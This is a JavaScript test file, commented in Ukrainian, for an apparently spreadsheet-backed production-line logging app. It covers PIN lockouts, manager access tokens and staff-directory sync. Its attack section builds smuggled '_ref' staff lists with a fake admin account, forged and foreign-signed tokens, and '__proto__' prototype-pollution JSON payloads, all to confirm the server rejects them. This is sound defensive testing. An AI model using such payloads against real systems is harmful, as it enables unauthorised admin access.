    assert.equal(adminLogin(P, 'E-109', '7788', 'кабінет').locked, true, 'у «Керівництво» особистим PIN — теж ні');
    // лінії працюють: вхід без PIN, записи (з позначкою «Не підтверджено»), аварійний PIN власника
    assert.equal(P.ok(login(P, 'E-103', undefined, 'новий пристрій')).level, 'none');
    assert.equal(P.ok(P.call('event', { line_id: 'L1', state: 'run', staff_id: 'E-101' })).event.auth, 'unverified');
    assert.equal(P.ok(P.admin('admin_check')).ok, true);
    // один лист керівникам
    assert.deepEqual(P.I.mails.map((x) => x.subject), ['Перевірку PIN призупинено для всіх: забагато невірних PIN']);
    const m = P.I.mails[0];
    assert.ok(m.to.includes('boss@example.com'));
    assert.match(m.body, /80 різних невірних PIN за 6 год \(усі люди й планшети разом\)/);
    assert.match(m.body, /Облік ліній → Зняти паузи входу/);
    for (const pin of REF_PINS) assert.ok(!pinInText(m.htmlBody + m.body, pin), 'PIN у листі');
    assert.match(P.rows('notices').filter((x) => /^lock:/.test(x['Ключ']))[0]['Ключ'], /^lock:all:\d{4}-\d\d-\d\d:[0-3]$/);
    assert.match(P.I.logs.map((l) => l.text).join('\n'), /Пауза входу після невірних PIN: для всіх/);
    // нові спроби під паузою нічого не додають
    for (let i = 0; i < 5; i++) assert.equal(login(P, 'E-102', String(4000 + i), 'x' + i).error, 'RATE_LIMIT');
    assert.equal(P.I.mails.length, 1);
    assert.equal(JSON.parse(P.I.cache.get('fl_lg_long')).n, 80);
    // меню «Зняти паузи входу» — або пауза минає сама через 6 годин
    assert.equal(J(P.G.unlockLogins()).ok, true);
    assert.equal(P.I.cache.get('fl_lg_long'), null);
    assert.equal(P.ok(login(P, 'E-101', '0427', 'новий пристрій')).level, 'pin');
    assert.equal(P.I.lock.held(), false);
  });
});

/* ================================================================== v1.2: права керівника */

describe('доступ керівника: особистий вхід (токен) і аварійний PIN власника', () => {
  test('токен керівника, що увійшов із PIN, відкриває адмін-дії (записи — під блокуванням); аварійний PIN діє й далі', () => {
    const P = refReady();
    const tok = adminTokenOf(P, 'E-105');
    assert.equal(P.ok(as(P, tok, 'admin_check')).ok, true);
    const b = P.ok(as(P, tok, 'bootstrap'));
    assert.equal(b.admin, true);
    assert.equal(b.settings.staff_source, REF.url, 'керівник бачить адресу довідника');
    assert.ok(b.staff.some((s) => s.id === 'E-110' && s.roles === 'stock.use'), 'і повний список персоналу з ролями');
    P.ok(as(P, tok, 'save', { table: 'lines', row: { id: 'L1', name: 'Лінія 1' } }));
    assert.equal(P.row('lines', 'L1')['Назва'], 'Лінія 1');
    P.ok(as(P, tok, 'settings_save', { values: { company: 'ТОВ «Тест»' } }));
    assert.equal(setting(P, 'company'), 'ТОВ «Тест»');
    P.ok(as(P, tok, 'save', { table: 'staff', row: { id: 'E-101', line_ids: 'L1' } }));
    assert.equal(P.row('staff', 'E-101')['Лінії'], 'L1');
    assert.equal(P.ok(as(P, tok, 'staff_sync')).total, 12);
    P.ok(as(P, tok, 'digest_preview'));
    P.ok(as(P, tok, 'notices'));
    // запис керівника — під блокуванням скрипту (зайняте → LOCKED), читання — без нього
    P.I.lock.hold();
    assert.equal(as(P, tok, 'save', { table: 'lines', row: { id: 'L2', name: 'Лінія 2' } }).error, 'LOCKED');
    assert.equal(as(P, tok, 'staff_sync').error, 'LOCKED');
    assert.equal(P.ok(as(P, tok, 'admin_check')).ok, true);
    P.I.lock.release();
    assert.equal(P.row('lines', 'L2'), undefined);
    // пакет від керівника: адмін-операції виконуються
    const r = P.ok(as(P, tok, 'batch', { ops: [{ op_id: 1, action: 'save', table: 'lines', row: { id: 'L2', name: 'Лінія 2' } },
      { op_id: 2, action: 'settings_save', values: { warn_days: 5 } }] }));
    assert.deepEqual(r.results.map((x) => x.ok), [true, true]);
    assert.equal(P.row('lines', 'L2')['Назва'], 'Лінія 2');
    // анулювання запису — з іменем керівника
    const op = tokenOf(P, 'E-101');
    P.ok(as(P, op, 'event', { id: 'e1', ts: P.iso(), line_id: 'L1', state: 'run', staff_id: 'E-101', operator: 'Демченко О. Т.' }, 'Планшет лінії 1'));
    assert.equal(P.row('events', 'e1')['Підтвердження особи'], 'PIN');
    P.ok(as(P, tok, 'void', { table: 'events', id: 'e1', note: 'Помилковий запис' }));
    assert.equal(P.row('events', 'e1')['Анульовано'], true);
    assert.match(P.row('events', 'e1')['Хто анулював'], /Шаблонна/);
    // аварійний PIN власника діє, як і раніше; невірний аварійний PIN не заважає особистому входу
    assert.equal(P.ok(P.admin('admin_check')).ok, true);
    assert.equal(P.ok(P.post({ action: 'admin_check', token: P.token, device: 'Планшет майстра', admin: wrongPin(P.pin, 0), op_token: tok })).ok, true);
    assert.equal(P.post({ action: 'admin_check', token: P.token, device: 'Планшет майстра', admin: wrongPin(P.pin, 0) }).error, 'ADMIN_REQUIRED');
    // без токена доступу особистий токен нічого не дає
    assert.equal(P.post({ action: 'admin_check', op_token: tok }).error, 'BAD_TOKEN');
    // ручний режим: керівник з аркуша «Персонал» із PIN — так само; без PIN — ні
    const Q = ready();
    Q.save('staff', { id: 'M1', name: 'Керівник Тестовий', role: 'manager', pin: '2580' });
    Q.save('staff', { id: 'M2', name: 'Керівник Без-Пін', role: 'manager' });
    Q.save('staff', { id: 'S1', name: 'Олена Коваленко', role: 'operator', pin: '1111' });
    assert.equal(Q.ok(as(Q, Q.ok(adminLogin(Q, 'M1', '2580')).token, 'admin_check')).ok, true);
    assert.equal(as(Q, Q.ok(login(Q, 'M2')).token, 'admin_check').error, 'ADMIN_REQUIRED');
    assert.equal(as(Q, Q.ok(login(Q, 'S1', '1111')).token, 'admin_check').error, 'ADMIN_REQUIRED');
  });

  test('без прав керівника → ADMIN_REQUIRED: оператор, вхід без PIN, підробка, чужий секрет, прострочений, роль забрали; до блокування й довідника справа не доходить', () => {
    const P = refReady();
    P.save('lines', { id: 'L1', name: 'Лінія 1' });
    const opens = P.I.calls.openById;
    const denied = (tok, what) => {
      assert.equal(as(P, tok, 'admin_check').error, 'ADMIN_REQUIRED', what);
      assert.equal(as(P, tok, 'admin_check').message, LinesCore.ERR_MSG.ADMIN_REQUIRED, what);
      assert.equal(as(P, tok, 'save', { table: 'lines', row: { id: 'LX', name: 'X' } }).error, 'ADMIN_REQUIRED', what);
      assert.equal(as(P, tok, 'staff_sync', { force: true }).error, 'ADMIN_REQUIRED', what);
      assert.equal(as(P, tok, 'settings_save', { values: { roles_admin: 'line.use', staff_source: '' } }).error, 'ADMIN_REQUIRED', what);
      assert.equal(as(P, tok, 'settings_save', { values: { staff_source: 'https://docs.google.com/spreadsheets/d/1OTHERbook0000000000000000000000000000000000/edit' } }).error, 'ADMIN_REQUIRED', what);
      assert.equal(as(P, tok, 'void', { table: 'events', id: 'e1' }).error, 'ADMIN_REQUIRED', what);
      assert.equal(as(P, tok, 'digest_preview').error, 'ADMIN_REQUIRED', what);
      const b = P.ok(as(P, tok, 'bootstrap'));
      assert.equal(b.admin, false, what);
      assert.equal('staff_source' in b.settings, false, what + ': адресу довідника планшет не бачить');
      const res = P.ok(as(P, tok, 'batch', { ops: [{ op_id: 1, action: 'save', table: 'lines', row: { id: 'LX', name: 'X' } },
        { op_id: 2, action: 'settings_save', values: { roles_admin: 'line.use' } }] })).results;
      assert.deepEqual(res.map((x) => x.error), ['ADMIN_REQUIRED', 'ADMIN_REQUIRED'], what);
      assert.equal(P.row('lines', 'LX'), undefined, what);
      assert.equal(setting(P, 'roles_admin'), 'line.admin mech.admin admin', what);
      assert.equal(setting(P, 'staff_source'), REF.url, what);
      assert.equal(P.I.calls.openById, opens, what + ': довідник не читався');
    };
    // оператор із PIN
    const op = tokenOf(P, 'E-101');
    denied(op, 'оператор');
    denied('', 'без токена');
    denied('щось', 'сміття');
    denied({ staff_id: 'E-105', level: 'pin' }, 'обʼєкт замість токена');
    // без прав запит відхиляється ще до блокування (і не чекає на нього)
    P.I.lock.hold();
    assert.equal(as(P, op, 'save', { table: 'lines', row: { id: 'LX', name: 'X' } }).error, 'ADMIN_REQUIRED');
    assert.equal(as(P, op, 'staff_sync').error, 'ADMIN_REQUIRED');
    P.I.lock.release();
    // підробки: зіпсований підпис, чуже імʼя у вірно підписаному токені, «підвищений» рівень
    const mgr = adminTokenOf(P, 'E-105');
    P.ok(as(P, mgr, 'admin_check'));
    denied(mgr.replace(/.$/, (c) => (c === '0' ? '1' : '0')), 'зіпсований підпис');
    denied(op.replace('E-101', 'E-105'), 'чуже імʼя в токені оператора');
    const noPin = P.ok(login(P, 'E-103'));
    denied(noPin.token, 'вхід без PIN');
    denied(noPin.token.replace('|none|', '|pin|').replace('E-103', 'E-105'), '«підвищений» токен');
    // токен керівника тієї самої людини з іншої таблиці (інший AUTH_SECRET)
    const Q = refReady();
    const foreign = adminTokenOf(Q, 'E-105');
    Q.ok(as(Q, foreign, 'admin_check'));
    denied(foreign, 'токен, підписаний іншим секретом');
    // … а з тим самим секретом — діє: підпис токена тримається саме на AUTH_SECRET
    Q.G.PropertiesService.getScriptProperties().setProperty('AUTH_SECRET', P.I.properties().AUTH_SECRET);
    assert.equal(Q.ok(as(Q, mgr, 'admin_check')).ok, true);
    // керівник без PIN у довіднику: вхід без PIN прав керівника не дає
    editRef(P, { 'E-109': { pin: '' } });
    P.ok(P.admin('staff_sync'));
    const weak = P.ok(login(P, 'E-109'));
    assert.equal(weak.level, 'none');
    assert.equal(weak.admin, false);
    const opens2 = P.I.calls.openById;
    assert.equal(as(P, weak.token, 'admin_check').error, 'ADMIN_REQUIRED');
    assert.equal(as(P, weak.token, 'staff_sync').error, 'ADMIN_REQUIRED');
    assert.equal(P.I.calls.openById, opens2);
    // роль керівника забрали в довіднику → після оновлення виданий раніше токен прав не дає
    P.ok(as(P, mgr, 'admin_check'));
    editRef(P, { 'E-105': { roles_del: 'line.admin' } });
    P.ok(P.admin('staff_sync'));
    assert.equal(as(P, mgr, 'admin_check').error, 'ADMIN_REQUIRED');
    assert.equal(P.ok(as(P, mgr, 'bootstrap')).admin, false);
    editRef(P, { 'E-105': { roles_del: '' } });
    P.ok(P.admin('staff_sync'));
    P.ok(as(P, mgr, 'admin_check'));
    // керівника звільнили
    editRef(P, { 'E-105': { status: 'Звільнений' } });
    P.ok(P.admin('staff_sync'));
    assert.equal(as(P, mgr, 'admin_check').error, 'ADMIN_REQUIRED');
    editRef(P, { 'E-105': { status: 'Активний' } });
    P.ok(P.admin('staff_sync'));
    P.ok(as(P, mgr, 'admin_check'));
    // прострочений вхід
    P.advance(15 * HOUR);
    assert.equal(as(P, mgr, 'admin_check').error, 'ADMIN_REQUIRED');
    assert.equal(P.ok(P.admin('admin_check')).ok, true, 'аварійний PIN — завжди');
  });
});

/* ================================================================== v1.2: атаки через _ref */

const FAKE_URL = 'https://docs.google.com/spreadsheets/d/1ATTACKERbook00000000000000000000000000000000/edit';
const FAKE_REF = {
  employees: [['emp_id', 'ПІБ повне', 'ПІБ короткий', 'pos_id', 'Статус', 'Email', 'PIN', 'Ролі додатково', 'Ролі відібрані'],
    ['HACK-1', 'Зловмисник Підставний Фейкович', 'Зловмисник П. Ф.', 'POS-X', 'Активний', 'hack@example.com', '0000', 'admin line.admin mech.admin line.use', '']],
  positions: [['pos_id', 'Назва посади', 'Підрозділ', 'Ролі типові'], ['POS-X', 'Директор', 'Адміністрація', 'admin line.admin line.use']]
};
/* підставної людини немає ні в таблиці, ні у відповідях; увійти нею не можна */
function assertNoFake(P, what) {
  for (const name of P.I.sheetNames()) {
    const text = JSON.stringify(P.I.sheet(name).values());
    assert.ok(!/HACK-1|Зловмисник|hack@example\.com|POS-X/.test(text), what + ': аркуш «' + name + '»');
  }
  assert.equal(login(P, 'HACK-1', '0000', 'пристрій зловмисника').error, 'NOT_FOUND', what);
  assert.equal(login(P, 'HACK-1', undefined, 'пристрій зловмисника').error, 'NOT_FOUND', what);
  assert.ok(!JSON.stringify(P.ok(P.admin('bootstrap'))).includes('HACK-1'), what);
}

describe('АТАКА: довідник персоналу, надісланий клієнтом (_ref), ніколи не використовується', () => {
  test('ручний режим: staff_sync із _ref відхилено; settings_save і пакет із _ref людей не додають і режим не перемикають', () => {
    const P = ready();
    configure(P);
    const before = staffCells(P);
    // staff_sync з аварійним PIN і підставним довідником
    let r = P.admin('staff_sync', { _ref: FAKE_REF, force: true });
    assert.equal(r.error, 'BAD_REQUEST');
    assert.match(r.message, /Довідник персоналу не підключено/);
    assert.equal(P.call('staff_sync', { _ref: FAKE_REF }).error, 'ADMIN_REQUIRED');
    // settings_save з _ref: звичайні значення зберігаються — і тільки
    P.ok(P.admin('settings_save', { values: { company: 'ТОВ «Атака»' }, _ref: FAKE_REF }));
    assert.equal(setting(P, 'company'), 'ТОВ «Атака»');
    // settings_save з _ref і адресою таблиці, якої сервер відкрити не може → нічого не збережено
    r = P.admin('settings_save', { values: { staff_source: FAKE_URL, company: 'ТОВ «Атака 2»' }, _ref: FAKE_REF });
    assert.equal(r.error, 'BAD_REQUEST');
    assert.match(r.message, /Не вдалося відкрити довідник персоналу/);
    assert.equal(P.I.calls.openById, 1, 'сервер сам спробував відкрити таблицю за адресою');
    assert.equal(setting(P, 'staff_source'), '');
    assert.equal(setting(P, 'company'), 'ТОВ «Атака»');
    // пакет: _ref у самому пакеті та в кожній операції
    r = P.ok(P.admin('batch', { _ref: FAKE_REF, ops: [
      { op_id: 1, action: 'staff_sync', _ref: FAKE_REF, force: true },
      { op_id: 2, action: 'settings_save', values: { staff_source: FAKE_URL }, _ref: FAKE_REF },
      { op_id: 3, action: 'settings_save', values: { staff_ref_employees: 'Люди' }, _ref: FAKE_REF },
      { op_id: 4, action: 'save', table: 'lines', row: { id: 'L9', name: 'Лінія 9' }, _ref: FAKE_REF },
      { op_id: 5, action: 'settings_save', values: { staff_source: '', warn_days: 3 }, _ref: FAKE_REF }
    ] }));
    assert.deepEqual(r.results.map((x) => [x.op_id, x.ok ? 'ok' : x.error]), [[1, 'BAD_REQUEST'], [2, 'BAD_REQUEST'], [3, 'BAD_REQUEST'], [4, 'ok'], [5, 'BAD_REQUEST']]);
    assert.match(r.results[4].message, /підключають і відключають окремим запитом, не в пакеті/, 'відключення довідника — теж лише окремим запитом');
    assert.match(r.results[0].message, /не можна надсилати в пакеті/);
    assert.match(r.results[1].message, /окремим запитом, не в пакеті/);
    assert.match(r.results[2].message, /окремим запитом, не в пакеті/);
    assert.equal(P.I.calls.openById, 1, 'пакет довідник не читає');
    assert.equal(setting(P, 'staff_source'), '');
    assert.equal(setting(P, 'staff_ref_employees'), '_REF_Employees');
    assert.notEqual(setting(P, 'warn_days'), '3', 'операцію з адресою довідника не виконано зовсім');
    assert.equal(P.row('lines', 'L9')['Назва'], 'Лінія 9');
    assert.equal(P.ok(P.call('bootstrap')).settings.staff_ref, false);
    assert.equal(staffCells(P), before, '«Персонал» не змінено');
    assertNoFake(P, 'ручний режим');
  });

  test('режим довідника: staff_sync, settings_save, пакет, параметри URL, GET і "__proto__" — у «Персонал» лише люди зі справжнього довідника', () => {
    const P = refReady();
    const before = staffCells(P);
    const tok = adminTokenOf(P, 'E-105');
    const parse = (out) => JSON.parse(out.getContent());
    // staff_sync: сервер читає справжній довідник, _ref клієнта викинуто (і з force)
    let r = P.ok(P.admin('staff_sync', { _ref: FAKE_REF, force: true }));
    assert.equal(r.total, 12);
    assert.equal(r.added + r.updated + r.deactivated, 0);
    r = P.ok(as(P, tok, 'staff_sync', { _ref: FAKE_REF }));
    assert.equal(r.total, 12);
    assert.equal(as(P, tokenOf(P, 'E-101'), 'staff_sync', { _ref: FAKE_REF }).error, 'ADMIN_REQUIRED');
    // _ref параметром URL (doPost доповнює тіло параметрами)
    r = parse(P.G.doPost({ postData: { contents: JSON.stringify({ action: 'staff_sync', token: P.token, admin: P.pin }), type: 'text/plain' },
      parameter: { _ref: JSON.stringify(FAKE_REF), force: '1' } }));
    assert.equal(r.total, 12);
    // GET (резервний канал): _ref у payload і окремим параметром
    r = parse(P.G.doGet({ parameter: { payload: JSON.stringify({ action: 'staff_sync', token: P.token, admin: P.pin, _ref: FAKE_REF, force: true }), _ref: 'x' } }));
    assert.equal(r.total, 12);
    // "__proto__" у JSON: _ref «у спадок» від підміненого прототипу
    const evil = '{"action":"staff_sync","token":' + JSON.stringify(P.token) + ',"admin":' + JSON.stringify(P.pin) +
      ',"force":true,"__proto__":{"_ref":' + JSON.stringify(FAKE_REF) + '}}';
    assert.ok(JSON.parse(evil).__proto__._ref, 'перевірка самого тесту: ключ "__proto__" є в JSON');
    r = parse(P.G.doGet({ parameter: { payload: evil } }));
    assert.equal(r.ok, true);
    assert.equal(r.total, 12);
    r = parse(P.G.doPost({ postData: { contents: evil, type: 'text/plain' }, parameter: {} }));
    assert.equal(r.total, 12);
    // пакет: операції з _ref і з "__proto__"
    const evilBatch = '{"action":"batch","token":' + JSON.stringify(P.token) + ',"admin":' + JSON.stringify(P.pin) + ',"ops":[' +
      '{"op_id":1,"action":"staff_sync","force":true,"__proto__":{"_ref":' + JSON.stringify(FAKE_REF) + '}},' +
      '{"op_id":2,"action":"staff_sync","_ref":' + JSON.stringify(FAKE_REF) + '},' +
      '{"op_id":3,"action":"settings_save","values":{"staff_source":' + JSON.stringify(FAKE_URL) + '},"_ref":' + JSON.stringify(FAKE_REF) + '},' +
      '{"op_id":4,"action":"settings_save","values":{"staff_ref_positions":"Посади"},"__proto__":{"_ref":' + JSON.stringify(FAKE_REF) + '}}]}';
    for (const res of [parse(P.G.doPost({ postData: { contents: evilBatch, type: 'text/plain' }, parameter: {} })), parse(P.G.doGet({ parameter: { payload: evilBatch } }))]) {
      assert.equal(res.ok, true);
      assert.deepEqual(res.results.map((x) => x.error), ['BAD_REQUEST', 'BAD_REQUEST', 'BAD_REQUEST', 'BAD_REQUEST']);
    }
    assert.equal(setting(P, 'staff_source'), REF.url);
    assert.equal(setting(P, 'staff_ref_positions'), '_REF_Positions');
    // settings_save з _ref: нова адреса, якої сервер відкрити не може; нові назви аркушів, яких немає
    r = P.admin('settings_save', { values: { staff_source: FAKE_URL }, _ref: FAKE_REF });
    assert.equal(r.error, 'BAD_REQUEST');
    r = P.admin('settings_save', { values: { staff_ref_employees: 'Люди зловмисника' }, _ref: FAKE_REF });
    assert.equal(r.error, 'BAD_REQUEST');
    assert.match(r.message, /немає аркуша «Люди зловмисника»/);
    // settings_save тієї самої адреси (без змін) з _ref — звичайне збереження
    P.ok(P.admin('settings_save', { values: { staff_source: REF.url, company: 'ТОВ «Атака»' }, _ref: FAKE_REF }));
    assert.equal(setting(P, 'staff_source'), REF.url);
    assert.equal(setting(P, 'staff_ref_employees'), '_REF_Employees');
    assert.equal(staffCells(P), before, '«Персонал» не змінено');
    assertNoFake(P, 'режим довідника');
    // люди справжнього довідника на місці
    assert.equal(P.rows('staff').length, 11);
    assert.equal(P.ok(login(P, 'E-101', '0427')).level, 'pin');
  });

  test('сам сервер кладе в запит лише щойно прочитаний довідник і прибирає його після дії; до ядра клієнтський _ref не доходить', () => {
    const P = refReady();
    const seen = [];
    const real = P.G.LinesCore.createApp;
    // підглядаємо, що отримує ядро
    P.G.LinesCore.createApp = function (store, env) {
      const app = real(store, env), handle = app.handle;
      app.handle = function (req, ctx) {
        seen.push({ action: req.action, ref: req._ref ? { id: req._ref.id, rows: req._ref.employees.length } : null,
          own: Object.keys(req).includes('_ref'), ops: Array.isArray(req.ops) ? Array.from(req.ops, (o) => Object.keys(o).includes('_ref') || o._ref !== undefined) : null });
        return handle(req, ctx);
      };
      return app;
    };
    try {
      const req = { action: 'staff_sync', token: P.token, admin: P.pin, _ref: FAKE_REF };
      assert.equal(J(P.G.handleRequest_(req)).ok, true);
      assert.equal(Object.keys(req).includes('_ref'), false, 'після дії довідника в запиті немає');
      P.ok(P.admin('bootstrap', { _ref: FAKE_REF }));
      P.ok(P.admin('settings_save', { values: { company: 'ТОВ' }, _ref: FAKE_REF }));
      P.ok(P.admin('batch', { _ref: FAKE_REF, ops: [{ op_id: 1, action: 'ping', _ref: FAKE_REF }, { op_id: 2, action: 'staff_sync', _ref: FAKE_REF }] }));
      assert.equal(login(P, 'E-101', '0427').ok, true);
      // "__proto__" у JSON (POST і резервний GET): «успадкований» _ref до ядра теж не доходить
      const evil = (action) => '{"action":"' + action + '","token":' + JSON.stringify(P.token) + ',"admin":' + JSON.stringify(P.pin) +
        ',"__proto__":{"_ref":' + JSON.stringify(FAKE_REF) + '}}';
      assert.equal(JSON.parse(P.G.doPost({ postData: { contents: evil('history'), type: 'text/plain' }, parameter: {} }).getContent()).ok, true);
      assert.equal(JSON.parse(P.G.doGet({ parameter: { payload: evil('dashboard') } }).getContent()).ok, true);
      assert.equal(JSON.parse(P.G.doGet({ parameter: { payload: evil('recompute') } }).getContent()).ok, true);
    } finally { P.G.LinesCore.createApp = real; }
    const sync = seen.filter((x) => x.action === 'staff_sync');
    assert.equal(sync.length, 1);
    assert.deepEqual(sync[0].ref, { id: REF.id, rows: 14 }, 'справжній довідник: рядок-назва, заголовки і 12 людей');
    const rest = seen.filter((x) => x.action !== 'staff_sync');
    assert.deepEqual([...new Set(rest.map((x) => x.action))].sort(), ['batch', 'bootstrap', 'dashboard', 'history', 'login', 'recompute', 'settings_save']);
    for (const x of rest) {
      assert.equal(x.own, false, x.action + ': _ref до ядра не дійшов');
      assert.equal(x.ref, null, x.action);
      if (x.ops) assert.deepEqual(x.ops, [false, false], 'операції пакета — без _ref');
    }
  });
});

/* ================================================================== v1.2: staff_sync */

describe('staff_sync: «Оновити зараз» — довідник читає сам сервер', () => {
  test('підключення: у «Персонал» — лише дозволені стовпці; зміни довідника (новий PIN, звільнення, роль, нова людина) → «Персонал»; «Лінії» зберігаються', () => {
    const P = refReady();
    assert.deepEqual({ ...P.sync, issues: P.sync.issues.length, synced_at: undefined, note: undefined },
      { ok: true, total: 12, active: 11, added: 11, updated: 0, deactivated: 0, with_pin: 9, can_use: 10, can_admin: 2, issues: 0, issues_total: 0, synced_at: undefined, note: undefined });
    assert.equal(P.sync.synced_at, new Date(NOW).toISOString());
    assert.match(P.sync.note, /^Оновлено 25\.09\.2026 09:00\. Активних працівників: 11, з PIN: 9\. Додано: 11, змінено: 0, вимкнено: 0\.$/);
    assert.equal(setting(P, 'staff_sync_note'), P.sync.note);
    assert.equal(setting(P, 'staff_synced_at'), P.sync.synced_at);
    assert.equal(P.I.calls.openById, 1, 'довідник відкрито один раз — лише для читання');
    // аркуш «Персонал»: люди з довідника; PIN — тільки ключований хеш
    assert.equal(P.rows('staff').length, 11);
    assert.equal(P.row('staff', 'E-112'), undefined, 'звільненого, якого в «Персонал» не було, не додано');
    for (const x of REF.people.filter((q) => q.active)) {
      const row = P.row('staff', x.id);
      assert.deepEqual([row['ПІБ'], row['ПІБ коротко'], row['Посада'], row['Підрозділ'], row['ID посади'], row['Ролі доступу'], row['Email'], row['PIN'], row['Джерело'], row['Активний'], row['Лінії']],
        [x.name, x.short_name, x.position, x.department, x.pos_id, x.roles.join(' '), x.email, '', 'Довідник', true, ''], x.id);
      assert.equal(/^[0-9a-f]{64}$/.test(row['PIN (хеш)']), x.has_pin, x.id + ': хеш PIN');
      if (!x.has_pin) assert.equal(row['PIN (хеш)'], '', x.id);
      assert.equal(row['Оновлено з довідника'].toISOString(), new Date(NOW).toISOString(), x.id);
      // «Роль в обліку» — лише для показу: за текстом посади; хто має доступ до «Керівництва» — «Керівник»
      assert.equal(row['Роль в обліку'], { 'POS-010': 'Оператор', 'POS-020': 'Наладчик', 'POS-030': 'Керівник', 'POS-040': 'Механік', 'POS-050': 'Керівник', 'POS-060': 'Оператор' }[x.pos_id], x.id);
    }
    // примітка на аркуші: список веде довідник
    const ST = P.sheet('staff');
    assert.match(ST.noteAt(1, ST.col('ID')), /Персонал підключено до довідника підприємства/);
    assert.match(ST.noteAt(1, ST.col('ID')), /редагують лише стовпець «Лінії»/);
    // застосунок: керівник бачить усіх активних, планшет — тих, хто може працювати на лініях
    const b = P.ok(P.admin('bootstrap')), t = P.ok(P.call('bootstrap'));
    assert.equal(b.settings.staff_ref, true);
    assert.equal(t.settings.staff_ref, true);
    for (const x of REF.people.filter((q) => q.active)) {
      const s = b.staff.find((q) => q.id === x.id);
      assert.deepEqual([s.has_pin, s.can_use, s.can_admin, s.source, s.roles], [x.has_pin, x.can_use, x.can_admin, 'ref', x.roles.join(' ')], x.id);
      assert.equal(t.staff.some((q) => q.id === x.id), x.can_use, x.id + ': у списку планшета');
    }
    assert.equal(t.staff.length, 10);
    // у застосунку для людей із довідника змінюються лише «Лінії»
    P.save('lines', { id: 'L1', name: 'Лінія 1' });
    P.ok(P.admin('save', { table: 'staff', row: { id: 'E-101', line_ids: 'L1', name: 'Інше імʼя', pin: '9999', role: 'manager' } }));
    assert.equal(P.row('staff', 'E-101')['Лінії'], 'L1');
    assert.equal(P.row('staff', 'E-101')['ПІБ'], refPerson('E-101').name);
    assert.equal(P.row('staff', 'E-101')['PIN'], '');
    assert.equal(P.admin('save', { table: 'staff', row: { id: 'NEW1', name: 'Нова Людина', role: 'manager', pin: '1111' } }).error, 'BAD_REQUEST');
    assert.equal(P.admin('remove', { table: 'staff', id: 'E-101' }).error, 'BAD_REQUEST');
    assert.equal(login(P, 'E-101', '9999').error, 'BAD_PIN');
    // зміни в довіднику
    P.advance(30 * MIN);
    editRef(P, {
      'E-101': { pin: '8642' },                                  // новий PIN
      'E-102': { status: 'Звільнений' },                         // звільнено
      'E-103': { name: 'Вигадана-Нова Марія Іванівна' },         // змінила прізвище
      'E-106': { roles_del: '' }                                 // повернули роль керівника
    }, [{ id: 'E-201', name: 'Новенький Тарас Демович', short_name: 'Новенький Т. Д.', pos_id: 'POS-020', status: 'Активний', email: '', pin: '2020',
      roles_add: '', roles_del: '', phone: 'TEL-FAKE-000-00-21', birth: 'DOB-FAKE-1900-01-21', password: 'PASSWORD-FAKE-21-do-not-use' }]);
    const r = P.ok(P.admin('staff_sync'));
    // E-101: змінився лише PIN — у «змінено» це не потрапляє (підсумок не має відповідати на питання «чи вгадано PIN»)
    assert.deepEqual([r.total, r.active, r.added, r.updated, r.deactivated, r.with_pin, r.can_use, r.can_admin, r.issues_total], [13, 11, 1, 2, 1, 9, 10, 3, 0]);
    assert.equal(P.I.calls.openById, 2);
    assert.equal(r.synced_at, P.iso());
    assert.equal(setting(P, 'staff_synced_at'), P.iso());
    assert.match(setting(P, 'staff_sync_note'), /^Оновлено 25\.09\.2026 09:30\. Активних працівників: 11, з PIN: 9\. Додано: 1, змінено: 2, вимкнено: 1\.$/);
    assert.equal(login(P, 'E-101', '0427', 'T7').error, 'BAD_PIN', 'старий PIN уже не діє');
    assert.equal(P.ok(login(P, 'E-101', '8642', 'T7')).level, 'pin');
    assert.equal(P.row('staff', 'E-101')['Лінії'], 'L1', '«Лінії» зберігаються');
    assert.equal(login(P, 'E-102', '2468', 'T7').error, 'NOT_FOUND', 'звільнений увійти не може');
    const gone = P.row('staff', 'E-102');
    assert.deepEqual([gone['Активний'], gone['PIN (хеш)'], gone['ПІБ']], [false, '', refPerson('E-102').name], 'рядок лишається (на нього посилаються журнали), хеш PIN стерто');
    assert.equal(P.row('staff', 'E-103')['ПІБ'], 'Вигадана-Нова Марія Іванівна');
    assert.equal(P.ok(adminLogin(P, 'E-106', '3344', 'T7')).admin, true);
    assert.equal(P.ok(login(P, 'E-201', '2020', 'T7')).staff.position, 'Наладчик');
    // людину прибрали з довідника зовсім → вимкнено; без змін → «Змін немає»
    editRef(P, {}, [], ['E-107']);
    const refSnap = () => JSON.stringify([P.ref.sheetNames(), P.ref.sheet(REF.sheets.employees).values(), P.ref.sheet(REF.sheets.positions).values()]);
    const refBefore = refSnap();
    const r2 = P.ok(P.admin('staff_sync'));
    assert.deepEqual([r2.total, r2.active, r2.added, r2.updated, r2.deactivated], [12, 10, 0, 0, 1]);
    assert.equal(P.row('staff', 'E-107')['Активний'], false);
    assert.equal(login(P, 'E-107', '5566', 'T7').error, 'NOT_FOUND');
    const r3 = P.ok(P.admin('staff_sync'));
    assert.equal(r3.added + r3.updated + r3.deactivated, 0);
    assert.match(r3.note, /Змін немає\.$/);
    assert.equal(P.I.lock.held(), false);
    // довідник сервер лише читає
    assert.equal(refSnap(), refBefore);
    assert.ok(!Object.keys(P.I.calls).some((k) => /^(setValues?|appendRow|clear\w*|insert\w*|delete\w*):_REF_/.test(k)), 'жодного запису в аркуші довідника');
  });

  test('зауваження до довідника: поганий PIN, невідома посада, повтор emp_id — у підсумку, без значення PIN; люди все одно потрапляють у «Персонал»', () => {
    const P = refReady();
    editRef(P, {
      'E-101': { pin: '77x77' },                                 // не цифри
      'E-102': { pin: '427', pin_number: true },                 // число, що втратило нуль на початку
      'E-104': { pos_id: 'POS-999' }                             // посади немає в довіднику посад
    }, [{ id: 'E-103', name: 'Повтор Ідентифікатора', short_name: '', pos_id: 'POS-010', status: 'Активний', email: '', pin: '6060', roles_add: '', roles_del: '' },
      { id: 'E-300', name: 'Поштова Адреса Невірна', short_name: '', pos_id: 'POS-010', status: 'Активний', email: 'не-пошта', pin: '', roles_add: 'line.use', roles_del: '' }]);
    const r = P.ok(P.admin('staff_sync'));
    const by = (id) => r.issues.filter((x) => x.emp_id === id).map((x) => x.problem);
    assert.deepEqual(by('E-101'), ['bad_pin']);
    assert.deepEqual(by('E-102'), ['pin_padded']);
    assert.equal(P.ok(login(P, 'E-102', '0427')).level, 'pin', 'число, коротше за 4 цифри, — це PIN із нулем на початку');
    assert.equal(login(P, 'E-102').error, 'PIN_REQUIRED', 'без PIN людина не лишається');
    assert.deepEqual(by('E-104'), ['no_position']);
    assert.deepEqual(by('E-103'), ['duplicate']);
    assert.deepEqual(by('E-300'), ['bad_email']);
    assert.equal(r.issues_total, r.issues.length);
